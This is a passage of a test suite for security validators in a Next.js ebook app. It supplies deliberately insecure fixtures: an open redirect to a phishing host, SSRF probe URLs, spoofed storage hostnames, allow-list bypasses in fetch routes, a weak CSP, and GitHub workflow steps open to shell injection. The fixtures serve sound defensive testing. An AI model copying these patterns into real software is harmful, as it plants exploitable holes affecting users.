        // sanitizeRedirectPath and resolveCanonicalAuthOrigin mentioned only in comment!
        export async function GET(request: Request) {
          const { searchParams } = new URL(request.url);
          if (searchParams.get('ext')) {
            redirect('https://phishing.example/login' as string);
          }
          const next = searchParams.get('next') || '/';
          return NextResponse.redirect(next);
        }
      `;
      const redirectViolations: Array<{ issue: string }> = sastValidators.validateRedirectRoutesAst(
        badRedirects,
        'src/app/unsafe/route.ts'
      );
      expect(redirectViolations.some((v) => v.issue.includes('Hardcoded external HTTP redirect'))).toBe(true);
      expect(redirectViolations.some((v) => v.issue.includes('sanitizeRedirectPath and resolveCanonicalAuthOrigin'))).toBe(true);
    });
  });

  describe('validatePublicDomainFilterAst', () => {
    it('passes live useBooks.ts and refactored parameter names while rejecting commented or missing filters', () => {
      const useBooksCode = fs.readFileSync(
        path.join(ROOT_DIR, 'src/hooks/queries/useBooks.ts'),
        'utf-8'
      );
      expect(sastValidators.validatePublicDomainFilterAst(useBooksCode)).toEqual([]);

      const renamedParamFilter = `
        export function filterPublicDomain(items: Array<{ copyright?: boolean }>) {
          return items.filter((entry) => entry.copyright !== true);
        }
      `;
      expect(sastValidators.validatePublicDomainFilterAst(renamedParamFilter)).toEqual([]);

      const commentOnlyFilter = `
        // b.copyright !== true
        export function filterBroken(items: Array<{ copyright?: boolean }>) {
          return items.filter((entry) => Boolean(entry));
        }
      `;
      const filterViolations = sastValidators.validatePublicDomainFilterAst(commentOnlyFilter);
      expect(filterViolations).toEqual([
        'useBooks.ts does not enforce public domain filter (b.copyright !== true).',
      ]);
    });
  });

  describe('validateRule9AuthStoreParityAst', () => {
    it('passes live useAuthStore.ts parity against schema tables and local stores, and rejects missing or comment-only wipes', () => {
      const schemaSql = fs.readFileSync(path.join(ROOT_DIR, 'supabase/schema.sql'), 'utf-8');
      const tableDefRegex =
        /CREATE\s+TABLE\s+(?:IF\s+NOT\s+EXISTS\s+)?public\.([a-z0-9_]+)\s*\(([\s\S]*?)\r?\n\);/gi;
      const userScopedTables: string[] = [];
      let match: RegExpExecArray | null;
      while ((match = tableDefRegex.exec(schemaSql)) !== null) {
        if (/REFERENCES\s+auth\.users\s*\(\s*id\s*\)/i.test(match[2])) {
          userScopedTables.push(match[1]);
        }
      }

      const storesDir = path.join(ROOT_DIR, 'src/stores');
      const exemptStores = new Set(['useAuthStore.ts', 'useJurisdictionStore.ts']);
      const storeNames = fs
        .readdirSync(storesDir)
        .filter(
          (f) =>
            /^use[A-Z][a-zA-Z0-9]*Store\.ts$/.test(f) &&
            !f.endsWith('.test.ts') &&
            !exemptStores.has(f)
        )
        .map((f) => f.replace(/\.ts$/, ''));

      const authStoreCode = fs.readFileSync(
        path.join(ROOT_DIR, 'src/stores/useAuthStore.ts'),
        'utf-8'
      );
      expect(
        sastValidators.validateRule9AuthStoreParityAst(authStoreCode, {
          userScopedTables,
          storeNames,
          requiredDeviceCleanupCalls: [
            'clearAllOfflineBooks',
            'clearCachedBookPassages',
            'clearCachedQuotePool',
          ],
          enforceFailClosedDelete: true,
          requireGuestDeviceWipe: true,
        })
      ).toEqual([]);

      const commentSpoofAuthStore = `
        // useBookshelfStore is mentioned only in comments!
        async function runCleanup() {
          const { useReaderStore } = await import('@/stores/useReaderStore');
          useReaderStore.getState().resetReaderSession();
        }
        async function clearLocalUserStores() {
          await runCleanup();
        }
        export const useAuthStore = () => ({
          clearLocalUserStores,
          clearGuestDeviceData: async () => {
            await supabase.from('profiles').delete();
            await clearLocalUserStores({ wipeDeviceStorage: false });
          },
          deleteAccount: async () => {
            for (const tbl of ['profiles']) {
              await supabase.from(tbl).delete();
            }
            try {
              await supabase.rpc('delete_current_user');
            } catch {}
          },
        });
      `;
      const rule9Violations: string[] = sastValidators.validateRule9AuthStoreParityAst(
        commentSpoofAuthStore,
        {
          userScopedTables: ['profiles', 'user_accolades'],
          storeNames: ['useReaderStore', 'useBookshelfStore'],
          requiredDeviceCleanupCalls: ['clearAllOfflineBooks', 'clearCachedQuotePool'],
          enforceFailClosedDelete: true,
          requireGuestDeviceWipe: true,
        }
      );
      expect(
        rule9Violations.some(
          (v) => v.includes('public.user_accolades') && v.includes('deleteAccount()')
        )
      ).toBe(true);
      expect(
        rule9Violations.some(
          (v) => v.includes('Store "useBookshelfStore"') && v.includes('clearLocalUserStores()')
        )
      ).toBe(true);
      expect(
        rule9Violations.some((v) => v.includes('Account Deletion Fail-Closed Parity'))
      ).toBe(true);
      expect(
        rule9Violations.some((v) => v.includes('clearAllOfflineBooks()') && v.includes('clearLocalUserStores()'))
      ).toBe(true);
      expect(
        rule9Violations.some((v) => v.includes('clearCachedQuotePool()'))
      ).toBe(true);
      expect(
        rule9Violations.some((v) => v.includes('strictly device-local'))
      ).toBe(true);
      expect(
        rule9Violations.some((v) => v.includes('wipeDeviceStorage: true'))
      ).toBe(true);
      expect(rule9Violations.some((v) => v.includes('public.profiles'))).toBe(false);
      expect(rule9Violations.some((v) => v.includes('useReaderStore'))).toBe(false);
    });
  });

  describe('validateLiveHttpSecurityResponse', () => {
    it('passes valid production headers, 400 SSRF rejections, and origin-locked redirects while rejecting regressions', () => {
      const loopbackOrigin = ['http:', '', '127.0.0.1:4321'].join('/');

      expect(
        sastValidators.validateLiveHttpSecurityResponse(
          {
            path: '/',
            expectedStatus: 200,
            expectSecurityHeaders: true,
            forbidStackTraces: true,
          },
          {
            status: 200,
            headers: {
              'x-frame-options': 'DENY',
              'x-content-type-options': 'nosniff',
              'cross-origin-opener-policy': 'same-origin',
              'strict-transport-security': 'max-age=63072000; includeSubDomains; preload',
              'referrer-policy': 'strict-origin-when-cross-origin',
              'permissions-policy': 'camera=(), microphone=(), geolocation=()',
              'content-security-policy':
                "default-src 'self'; script-src 'self' 'nonce-MTIzNDU2Nzg5MDEyMzQ1Ng==' 'strict-dynamic' https://challenges.cloudflare.com; style-src 'self' 'unsafe-inline'; worker-src 'self' blob:; object-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'",
            },
            body: '<!doctype html><html><body><script nonce="MTIzNDU2Nzg5MDEyMzQ1Ng=="></script>Bookarium</body></html>',
          }
        )
      ).toEqual([]);

      expect(
        sastValidators.validateLiveHttpSecurityResponse(
          {
            path: '/',
            expectedStatus: 200,
            expectSecurityHeaders: true,
            expectCspNonce: true,
            forbidStackTraces: true,
          },
          {
            status: 200,
            headers: {
              'x-frame-options': 'DENY',
              'x-content-type-options': 'nosniff',
              'cross-origin-opener-policy': 'same-origin',
              'strict-transport-security': 'max-age=63072000; includeSubDomains; preload',
              'referrer-policy': 'strict-origin-when-cross-origin',
              'permissions-policy': 'camera=(), microphone=(), geolocation=()',
              'content-security-policy':
                "default-src 'self'; script-src 'self' 'nonce-MTIzNDU2Nzg5MDEyMzQ1Ng==' 'strict-dynamic' https://challenges.cloudflare.com; style-src 'self' 'unsafe-inline'; worker-src 'self' blob:; object-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'",
            },
            body: '<!doctype html><html><body><script nonce="MTIzNDU2Nzg5MDEyMzQ1Ng=="></script></body></html>',
          }
        )
      ).toEqual([]);

      const badNonceViolations: string[] = sastValidators.validateLiveHttpSecurityResponse(
        {
          path: '/',
          expectedStatus: 200,
          expectCspNonce: true,
        },
        {
          status: 200,
          headers: {
            'x-nonce': 'leaked-nonce',
            'content-security-policy':
              "default-src 'self'; script-src 'self' 'nonce-MTIzNDU2Nzg5MDEyMzQ1Ng=='; worker-src 'self' blob:; object-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'",
          },
          body: '<!doctype html><html><body>No matching nonce script</body></html>',
        }
      );
      expect(badNonceViolations.some((v) => v.includes("'strict-dynamic'"))).toBe(true);
      expect(badNonceViolations.some((v) => v.includes('x-nonce header must not be exposed'))).toBe(true);
      expect(badNonceViolations.some((v) => v.includes('did not stamp matching nonce='))).toBe(true);

      const forbiddenApiNonceViolations: string[] = sastValidators.validateLiveHttpSecurityResponse(
        {
          path: '/api/books?unknown_param=1',
          expectedStatus: 400,
          forbidCspNonce: true,
        },
        {
          status: 400,
          headers: {
            'x-nonce': 'leaked',
            'content-security-policy': "default-src 'self'; script-src 'self' 'nonce-MTIzNDU2Nzg5MDEyMzQ1Ng=='",
          },
          body: '{"error":"bad"}',
        }
      );
      expect(forbiddenApiNonceViolations.some((v) => v.includes('must not emit per-request CSP nonces'))).toBe(true);
      expect(forbiddenApiNonceViolations.some((v) => v.includes('x-nonce header must not be exposed'))).toBe(true);

      expect(
        sastValidators.validateLiveHttpSecurityResponse(
          {
            path: '/api/books/content?url=https://evil.example/secret.txt',
            expectedStatus: 400,
            expectNoStoreCache: true,
            expectCrossOriginResourcePolicy: 'same-origin',
            forbidStackTraces: true,
          },
          {
            status: 400,
            headers: {
              'cache-control': 'no-store, max-age=0',
              'cross-origin-resource-policy': 'same-origin',
            },
            body: '{"error":"Invalid URL"}',
          }
        )
      ).toEqual([]);

      expect(
        sastValidators.validateLiveHttpSecurityResponse(
          {
            path: '/auth/callback?next=https://evil.example/phish',
            expectedRedirectOrigin: loopbackOrigin,
            forbiddenRedirectHosts: ['evil.example'],
          },
          {
            status: 307,
            headers: {
              location: `${loopbackOrigin}/?auth_error=verification_failed`,
            },
            body: '',
          }
        )
      ).toEqual([]);

      expect(
        sastValidators.validateLiveHttpSecurityResponse(
          {
            path: '/auth/callback?next=https://evil.example/phish',
            allowedRedirectOrigins: [
              loopbackOrigin,
              ['http:', '', 'localhost:41234'].join('/'),
            ],
            forbiddenRedirectHosts: ['evil.example'],
          },
          {
            status: 307,
            headers: {
              location: `${['http:', '', 'localhost:41234'].join('/')}/?auth_error=verification_failed`,
            },
            body: '',
          }
        )
      ).toEqual([]);

      const wrongPortViolations: string[] = sastValidators.validateLiveHttpSecurityResponse(
        {
          path: '/auth/callback?next=https://evil.example/phish',
          allowedRedirectOrigins: [
            loopbackOrigin,
            ['http:', '', 'localhost:41234'].join('/'),
          ],
          forbiddenRedirectHosts: ['evil.example'],
        },
        {
          status: 307,
          headers: {
            location: `${['http:', '', 'localhost:3000'].join('/')}/?auth_error=verification_failed`,
          },
          body: '',
        }
      );
      expect(wrongPortViolations.some((v) => v.includes('open redirect escaped'))).toBe(true);

      const headerViolations: string[] = sastValidators.validateLiveHttpSecurityResponse(
        {
          path: '/',
          expectedStatus: 200,
          expectSecurityHeaders: true,
          forbidStackTraces: true,
        },
        {
          status: 500,
          headers: {
            'x-frame-options': 'SAMEORIGIN',
            'content-security-policy': "default-src 'self'; script-src 'unsafe-eval'",
          },
          body: 'Error: boom\n    at Object.<anonymous> (/app/page.tsx:10:2)',
        }
      );
      expect(headerViolations.some((v) => v.includes('expected HTTP 200, received 500'))).toBe(true);
      expect(headerViolations.some((v) => v.includes('X-Frame-Options must be "DENY"'))).toBe(true);
      expect(headerViolations.some((v) => v.includes("must not contain 'unsafe-eval'"))).toBe(true);
      expect(headerViolations.some((v) => v.includes('leaked internal stack trace'))).toBe(true);

      const openRedirectViolations: string[] = sastValidators.validateLiveHttpSecurityResponse(
        {
          path: '/auth/callback?next=https://evil.example/phish',
          expectedRedirectOrigin: loopbackOrigin,
          forbiddenRedirectHosts: ['evil.example'],
        },
        {
          status: 307,
          headers: {
            location: 'https://evil.example/phish',
          },
          body: '',
        }
      );
      expect(openRedirectViolations.some((v) => v.includes('open redirect escaped'))).toBe(true);
      expect(openRedirectViolations.some((v) => v.includes('leaked forbidden external host "evil.example"'))).toBe(true);
    });
  });

  describe('auditSecurityDocumentationParity', () => {
    it('passes when SECURITY.md compiled markers cover all live ESLint rules, SAST exports, DB table count, and feed integrity tokens', () => {
      const securityPlugin = require('../eslint-rules/bookarium-security.js');
      const liveRules = Object.keys(securityPlugin.rules);
      const liveExports = Object.keys(sastValidators);
      const compiledDoc = [
        '# Security Policy',
        '<!-- BEGIN:security-architecture -->',
        `PostgreSQL RLS enforced across all 14 database tables.`,
        `Active ESLint rules: ${liveRules.join(', ')}.`,
        `Stateless SAST validators: ${liveExports.join(', ')}.`,
        'Feed safety: scripts/sync-gutenberg-catalog.js verifies expectedBytes and companion .sha256 sidecars.',
        '<!-- END:security-architecture -->',
      ].join('\n');

      expect(
        sastValidators.auditSecurityDocumentationParity({
          securityMarkdown: compiledDoc,
          eslintRuleNames: liveRules,
          sastValidatorExports: liveExports,
          expectedDbTableCount: 14,
          syncCatalogText: 'const h = crypto.createHash("sha256"); const size = expectedBytes;',
        })
      ).toEqual([]);
    });

    it('flags missing markers, newly added undocumented ESLint rules or SAST exports, table-count drift, and missing feed integrity tokens', () => {
      const violations: string[] = sastValidators.auditSecurityDocumentationParity({
        securityMarkdown: [
          '# Security Policy',
          '<!-- BEGIN:security-architecture -->',
          'PostgreSQL RLS enforced across all 12 database tables.',
          '<!-- END:security-architecture -->',
        ].join('\n'),
        eslintRuleNames: ['no-unsafe-fetch', 'no-undocumented-10th-rule'],
        sastValidatorExports: ['validateEnvAndPrivilegeBoundariesAst', 'validateNewExperimentalGuard'],
        expectedDbTableCount: 14,
        syncCatalogText: 'crypto.createHash("sha256"); --list-only expectedBytes;',
      });

      expect(violations.some((v) => v.includes('no-undocumented-10th-rule'))).toBe(true);
      expect(violations.some((v) => v.includes('validateNewExperimentalGuard'))).toBe(true);
      expect(violations.some((v) => v.includes('expected RLS table count matching 14'))).toBe(true);
      expect(violations.some((v) => v.includes('sync-gutenberg-catalog.js'))).toBe(true);
      expect(violations.some((v) => v.includes('.sha256'))).toBe(true);
      expect(violations.some((v) => v.includes('expectedBytes'))).toBe(true);

      const strippedMarkers: string[] = sastValidators.auditSecurityDocumentationParity({
        securityMarkdown: '# Security Policy\nNo markers here.',
        eslintRuleNames: [],
        sastValidatorExports: [],
        expectedDbTableCount: 0,
      });
      expect(strippedMarkers.some((v) => v.includes('<!-- BEGIN:security-architecture -->'))).toBe(true);
    });
  });

  describe('auditLegalDocumentationParity', () => {
    it('passes against live privacy/page.tsx, copyright/page.tsx, and AccountDeleteModal.tsx specs', () => {
      const privacySource = fs.readFileSync(
        path.join(ROOT_DIR, 'src/app/(public)/privacy/page.tsx'),
        'utf-8'
      );
      const termsSource = fs.readFileSync(
        path.join(ROOT_DIR, 'src/app/(public)/terms/page.tsx'),
        'utf-8'
      );
      const copyrightSource = fs.readFileSync(
        path.join(ROOT_DIR, 'src/app/(public)/copyright/page.tsx'),
        'utf-8'
      );
      const deleteModalSource = fs.readFileSync(
        path.join(ROOT_DIR, 'src/components/account/AccountDeleteModal.tsx'),
        'utf-8'
      );
      const astParser = require('./ast-parser.js');
      const swMeta = astParser.extractServiceWorkerMetadata(ROOT_DIR);
      const runtimeSpec = astParser.extractRuntimeSpecConstants(ROOT_DIR);

      expect(
        sastValidators.auditLegalDocumentationParity({
          privacySource,
          termsSource,
          copyrightSource,
          deleteModalSource,
          swCacheName: swMeta.cacheName,
          maxCachedCovers: runtimeSpec.caches.maxCachedCovers,
          coverCacheTtlDays: runtimeSpec.caches.coverCacheTtlDays,
          defaultOfflineStorageLimitMb: runtimeSpec.stores.defaultOfflineStorageLimitMb,
          cdnTextSeconds: runtimeSpec.routeCache.contentText.sMaxAge,
          cdnCoverSeconds: runtimeSpec.routeCache.contentCover.sMaxAge,
        })
      ).toEqual([]);
      expect(
        sastValidators.auditLegalDocumentationParity({
          privacySource,
          termsSource: 'export default function TermsPage() { return null; }',
          copyrightSource,
          deleteModalSource,
          swCacheName: swMeta.cacheName,
          maxCachedCovers: runtimeSpec.caches.maxCachedCovers,
          coverCacheTtlDays: runtimeSpec.caches.coverCacheTtlDays,
          defaultOfflineStorageLimitMb: runtimeSpec.stores.defaultOfflineStorageLimitMb,
          cdnTextSeconds: runtimeSpec.routeCache.contentText.sMaxAge,
          cdnCoverSeconds: runtimeSpec.routeCache.contentCover.sMaxAge,
        }).join('\n')
      ).toContain('Terms documentation drift in src/app/(public)/terms/page.tsx');
    });

    it('detects SW/cache/cookie/CDN TTL drift, bare 300 duration false-positives, missing offlineStorageLimitMb, and missing AccountDeleteModal warnings', () => {
      const violations: string[] = sastValidators.auditLegalDocumentationParity({
        privacySource:
          '7. Infrastructure Partners Vercel Web Analytics duration-300 cover_cache 30-day Clear All Local Data',
        copyrightSource:
          'Works remain protected until at least 2026. Standard Ebooks 6. Open Cultural Preservation Partners cover_cache duration-300 gutenberg.readingroo.ms aleph.pglaf.org gutenberg.pglaf.org fallback HTTP mirrors',
        deleteModalSource: 'We sent a confirmation link.',
        swCacheName: 'bookarium-app-shell-v99',
        maxCachedCovers: 300,
        coverCacheTtlDays: 30,
        defaultOfflineStorageLimitMb: 100,
        cdnTextSeconds: 86400,
        cdnCoverSeconds: 2592000,
      });

      expect(violations.some((v) => v.includes('bookarium-app-shell-v99'))).toBe(true);
      expect(violations.some((v) => v.includes('300 covers') && v.includes('privacy/page.tsx'))).toBe(true);
      expect(violations.some((v) => v.includes('300 covers') && v.includes('copyright/page.tsx'))).toBe(true);
      expect(violations.some((v) => v.includes('100 MiB'))).toBe(true);
      expect(violations.some((v) => v.includes('bookarium-geo-country'))).toBe(true);
      expect(violations.some((v) => v.includes('86400'))).toBe(true);
      expect(violations.some((v) => v.includes('2592000'))).toBe(true);
      expect(violations.some((v) => v.includes('until at least 2026'))).toBe(true);
      expect(violations.some((v) => v.includes('Standard Ebooks'))).toBe(true);
      expect(violations.some((v) => v.includes('Open Cultural Preservation Partners'))).toBe(true);
      expect(violations.some((v) => v.includes('Infrastructure Partners'))).toBe(true);
      expect(violations.some((v) => /gutenberg\.readingroo\.ms/.test(v))).toBe(true);
      expect(violations.some((v) => /aleph\.pglaf\.org/.test(v))).toBe(true);
      expect(violations.some((v) => /gutenberg\.pglaf\.org/.test(v))).toBe(true);
      expect(violations.some((v) => v.includes('fallback HTTP mirrors'))).toBe(true);
      expect(
        violations.some((v) => v.includes('Project Gutenberg Literary Archive Foundation'))
      ).toBe(true);
      expect(violations.some((v) => v.includes('not officially affiliated'))).toBe(true);
      expect(violations.some((v) => v.includes('same browser'))).toBe(true);
      expect(violations.some((v) => v.includes('offline downloads'))).toBe(true);
    });

    it('strips JSX, single-line, and block/JSDoc comments before scanning legal disclosures', () => {
      const commentedOnly = `
        // bookarium-app-shell-v99 300 covers 30-day cover_cache 100 MiB bookarium-geo-country
        /* public, max-age=0, s-maxage=86400 public, max-age=86400, s-maxage=2592000 1836 1846 */
        {/* Clear All Local Data offline downloads Same-browser archive cache rsync ftp.ibiblio.org */}
        export default function Page() { return <main>Empty shell</main>; }
      `;
      const violations: string[] = sastValidators.auditLegalDocumentationParity({
        privacySource: commentedOnly,
        copyrightSource: commentedOnly,
        deleteModalSource: commentedOnly,
        swCacheName: 'bookarium-app-shell-v99',
        maxCachedCovers: 300,
        coverCacheTtlDays: 30,
        defaultOfflineStorageLimitMb: 100,
        cdnTextSeconds: 86400,
        cdnCoverSeconds: 2592000,
      });

      expect(violations.some((v) => v.includes('bookarium-app-shell-v99'))).toBe(true);
      expect(violations.some((v) => v.includes('300 covers') && v.includes('privacy/page.tsx'))).toBe(true);
      expect(violations.some((v) => v.includes('300 covers') && v.includes('copyright/page.tsx'))).toBe(true);
      expect(violations.some((v) => v.includes('bookarium-geo-country'))).toBe(true);
      expect(violations.some((v) => v.includes('offline downloads'))).toBe(true);
    });
  });

  describe('validateProxyAndAuthHardeningAst', () => {
    it('passes against live proxy, country-resolver, api-utils, auth callback, route guards, and supabase client modules', () => {
      expect(
        sastValidators.validateProxyAndAuthHardeningAst({
          proxyCode: fs.readFileSync(path.join(ROOT_DIR, 'src/proxy.ts'), 'utf-8'),
          countryResolverCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/country-resolver.ts'), 'utf-8'),
          apiUtilsCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/api-utils.ts'), 'utf-8'),
          authCallbackCode: fs.readFileSync(path.join(ROOT_DIR, 'src/app/auth/callback/route.ts'), 'utf-8'),
          coversRouteCode: fs.readFileSync(path.join(ROOT_DIR, 'src/app/covers/[file]/route.ts'), 'utf-8'),
          contentRouteCode: fs.readFileSync(path.join(ROOT_DIR, 'src/app/api/books/content/route.ts'), 'utf-8'),
          supabaseClientCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/supabase/client.ts'), 'utf-8'),
          supabaseServerCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/supabase/server.ts'), 'utf-8'),
          supabaseMiddlewareCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/supabase/middleware.ts'), 'utf-8'),
        })
      ).toEqual([]);
    });

    it('flags missing CSP header scrub, un-excluded stateless routes, missing guardContentAssetRequest, un-gated proxy/IP headers, missing callback no-store, or missing secure cookie binding', () => {
      const violations: string[] = sastValidators.validateProxyAndAuthHardeningAst({
        proxyCode: 'export const config = { matcher: ["/(.*)"] };',
        countryResolverCode: 'export const f = (h: Headers) => h.get("cf-ipcountry") || h.get("x-bookarium-country");',
        apiUtilsCode:
          'export const g = (h: Headers) => h.get("x-vercel-forwarded-for") || h.get("cf-connecting-ip") || h.get("x-real-ip");',
        authCallbackCode: 'export async function GET() { return NextResponse.redirect("/a"); }',
        coversRouteCode: 'export async function GET() { return new Response(); }',
        contentRouteCode: 'export async function GET() { return new Response(); }',
        supabaseClientCode: 'export const c = () => null;',
        supabaseServerCode: 'export const s = () => null;',
        supabaseMiddlewareCode: 'export const m = () => null;',
      });
      expect(violations.some((v) => v.includes('content-security-policy'))).toBe(true);
      expect(violations.some((v) => v.includes('exclude stateless CDN/API routes'))).toBe(true);
      expect(violations.some((v) => v.includes('guardContentAssetRequest'))).toBe(true);
      expect(violations.some((v) => v.includes('cf-ipcountry'))).toBe(true);
      expect(violations.some((v) => v.includes('allowProxyHeader'))).toBe(true);
      expect(violations.some((v) => v.includes('x-vercel-forwarded-for'))).toBe(true);
      expect(violations.some((v) => v.includes('cf-connecting-ip'))).toBe(true);
      expect(violations.some((v) => v.includes('x-real-ip'))).toBe(true);
      expect(violations.some((v) => v.includes('Cache-Control: no-store'))).toBe(true);
      expect(violations.some((v) => v.includes('secure'))).toBe(true);
    });
  });

  describe('validateCspBuilderAst', () => {
    it('passes live src/lib/csp.ts and rejects missing nonce bypasses, unsafe-inline scripts, ungated eval, or raw JSON-LD', () => {
      const liveCsp = fs.readFileSync(path.join(ROOT_DIR, 'src/lib/csp.ts'), 'utf-8');
      expect(sastValidators.validateCspBuilderAst(liveCsp)).toEqual([]);

      const badCsp = `
        export function generateCspNonce() { return 'static'; }
        export function shouldAttachDocumentCspNonce(pathname: string) { return !pathname.startsWith('/api/'); }
        export function buildContentSecurityPolicy() {
          return "script-src 'self' 'unsafe-inline' 'unsafe-eval'";
        }
        export function serializeJsonLd(data: unknown) { return JSON.stringify(data); }
      `;
      const cspViolations: string[] = sastValidators.validateCspBuilderAst(badCsp);
      expect(cspViolations.some((v) => v.includes('getRandomValues'))).toBe(true);
      expect(cspViolations.some((v) => v.includes('/covers/'))).toBe(true);
      expect(cspViolations.some((v) => v.includes('/og/'))).toBe(true);
      expect(cspViolations.some((v) => v.includes("worker-src 'self' blob:"))).toBe(true);
      expect(cspViolations.some((v) => v.includes("'unsafe-inline'"))).toBe(true);
      expect(cspViolations.some((v) => v.includes("'unsafe-eval'"))).toBe(true);
      expect(cspViolations.some((v) => v.includes('serializeJsonLd'))).toBe(true);

      const invertedTernaryCsp = `
        export function generateCspNonce() { return crypto.getRandomValues(new Uint8Array(16)); }
        export function shouldAttachDocumentCspNonce(pathname: string) {
          return !pathname.startsWith('/api/') && !pathname.startsWith('/covers/') && !pathname.startsWith('/og/');
        }
        export function buildContentSecurityPolicy(isDev: boolean) {
          return \`default-src 'self'; object-src 'none'; frame-ancestors 'none'; base-uri 'self'; form-action 'self'; worker-src 'self' blob:; script-src 'self' \${isDev ? '' : "'unsafe-eval'"}\`;
        }
        export function serializeJsonLd(data: unknown) { return JSON.stringify(data).replace(/</g, '\\\\u003c'); }
      `;
      const invertedViolations: string[] = sastValidators.validateCspBuilderAst(invertedTernaryCsp);
      expect(invertedViolations.some((v) => v.includes("'unsafe-eval'"))).toBe(true);
    });
  });

  describe('validateR2ClientSecurityAst', () => {
    it('passes live src/lib/r2-client.ts and rejects missing redirect:manual, globalThis.fetch bypasses, PG host fallbacks, or missing caps', () => {
      const liveR2 = fs.readFileSync(path.join(ROOT_DIR, 'src/lib/r2-client.ts'), 'utf-8');
      expect(sastValidators.validateR2ClientSecurityAst(liveR2)).toEqual([]);

      const badR2 = `
        export async function fetchR2BookText(id: number) {
          await globalThis.fetch(\`https://\${id}.r2.cloudflarestorage.com/key\`);
          return fetch('https://www.gutenberg.org/files/1/1-0.txt');
        }
      `;
      const r2Violations: string[] = sastValidators.validateR2ClientSecurityAst(badR2);
      expect(r2Violations.some((v) => v.includes('bucket traversal'))).toBe(true);
      expect(r2Violations.some((v) => v.includes('MAX_R2_BOOK_BYTES'))).toBe(true);
      expect(r2Violations.some((v) => v.includes('redirect: "manual"'))).toBe(true);
      expect(r2Violations.some((v) => v.includes('Project Gutenberg'))).toBe(true);

      const spoofedR2Templates = [
        'const bad = `https://evil.com/.r2.cloudflarestorage.com/${id}`;',
        'const bad = `https://${id}.r2.cloudflarestorage.com.evil.com/${id}`;',
        'const bad = `http://${id}.r2.cloudflarestorage.com/${id}`;',
        'const bad = `https://attacker@${id}.r2.cloudflarestorage.com/${id}`;',
      ];
      for (const spoofSnippet of spoofedR2Templates) {
        const spoofedSource = `
          const MAX_R2_BOOK_BYTES = 15 * 1024 * 1024;
          const MAX_R2_COVER_BYTES = 2 * 1024 * 1024;
          export async function run(id: string) {
            if (id.includes('..')) return null;
            ${spoofSnippet}
            return fetch(bad, { redirect: 'manual' });
          }
        `;
        const spoofViolations: string[] = sastValidators.validateR2ClientSecurityAst(spoofedSource);
        expect(spoofViolations.some((v) => v.includes('anchor upstream URLs'))).toBe(true);
      }
    });
  });

  describe('Track C Hardened SAST, Workflow, Lockfile, SQL & Pre-Commit Hook Validators', () => {
    it('enforces control-flow dominance, globalThis.fetch, and HOF/specifier handlers in validateApiRoutesSecurityAst', () => {
      const dominanceBypasses = [
        `export async function GET(req: Request) {
          RateLimiter.check();
          const urlParam = new URL(req.url).searchParams.get('u') || '';
          isAllowedR2EndpointUrl(urlParam);
          return globalThis.fetch(urlParam);
        }`,
        `export async function GET(req: Request) {
          RateLimiter.check();
          const urlParam = new URL(req.url).searchParams.get('u') || '';
          await fetch(urlParam);
          if (!isAllowedR2EndpointUrl(urlParam)) return Response.json({});
        }`,
        `export async function GET(req: Request) {
          RateLimiter.check();
          const urlParam = new URL(req.url).searchParams.get('u') || '';
          if (isAllowedR2EndpointUrl(urlParam)) {}
          return fetch(urlParam);
        }`,
        `export async function GET(req: Request) {
          RateLimiter.check();
          const urlParam = new URL(req.url).searchParams.get('u') || '';
          const allowFallback = true;
          if (isAllowedR2EndpointUrl(urlParam) || allowFallback) {
            return fetch(urlParam);
          }
          return Response.json({});
        }`,
        `export async function GET(req: Request) {
          RateLimiter.check();
          let urlParam = new URL(req.url).searchParams.get('u') || '';
          if (!isAllowedR2EndpointUrl(urlParam)) return Response.json({});
          urlParam = new URL(req.url).searchParams.get('evil') || '';
          return fetch(urlParam);
        }`,
      ];
      for (const badRoute of dominanceBypasses) {
        const res = sastValidators.validateApiRoutesSecurityAst(badRoute, 'src/app/api/test/route.ts');
        expect(res.some((v: { issue: string }) => v.issue.includes('Tainted user parameter'))).toBe(true);
      }

      const hofAndSpecifierMissingLimiter = `
        async function handlePost(req: Request) {
          return Response.json({ ok: true });
        }
        export { handlePost as POST };
        export const PUT = withAudit(async () => Response.json({ ok: true }));
      `;
      const handlerViolations = sastValidators.validateApiRoutesSecurityAst(
        hofAndSpecifierMissingLimiter,
        'src/app/api/test/route.js'
      );
      expect(handlerViolations.some((v: { issue: string }) => v.issue.includes('(POST)'))).toBe(true);
      expect(handlerViolations.some((v: { issue: string }) => v.issue.includes('(PUT)'))).toBe(true);

      const validDominatedRoute = `
        export async function GET(req: Request) {
          RateLimiter.check();
          const urlParam = new URL(req.url).searchParams.get('u') || '';
          if (!isAllowedR2EndpointUrl(urlParam)) {
            return Response.json({ error: 'Invalid' }, { status: 400 });
          }
          return fetch(urlParam);
        }
      `;
      expect(
        sastValidators.validateApiRoutesSecurityAst(validDominatedRoute, 'src/app/api/test/route.ts')
      ).toEqual([]);
    });

    it('rejects expanded GitHub workflow untrusted context spans, comment-masked scalar blocks, write-all, and top-level write scopes', () => {
      const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'bookarium-wf-trackc-'));
      try {
        fs.writeFileSync(
          path.join(tmpDir, 'bad-context.yml'),
          `name: Bad Contexts
on: [workflow_dispatch]
permissions:
  contents: read
  packages: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: | # allow comment after pipe
          echo "\${{ format('{0}', inputs.tag) }}"
          echo "\${{ toJSON(github.event.pull_request) }}"
          echo "\${{ needs.prep.outputs.version }}"
          echo "\${{ github.ref }}"
`,
          'utf-8'
        );
        fs.writeFileSync(
          path.join(tmpDir, 'write-all.yml'),
          `name: Write All
on: [push]
permissions: write-all
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
`,
          'utf-8'
        );
        const violations: string[] = sastValidators.validateGitHubWorkflowSecurity(tmpDir, tmpDir);
        expect(violations.some((v) => v.includes('packages: write') || v.includes('Top-level permissions must remain read-only'))).toBe(true);
        expect(violations.some((v) => v.includes('permissions: write-all'))).toBe(true);
        const injectionMatches = violations.filter((v) => v.includes('Shell Injection risk'));
        expect(injectionMatches).toHaveLength(4);
      } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
      }
    });

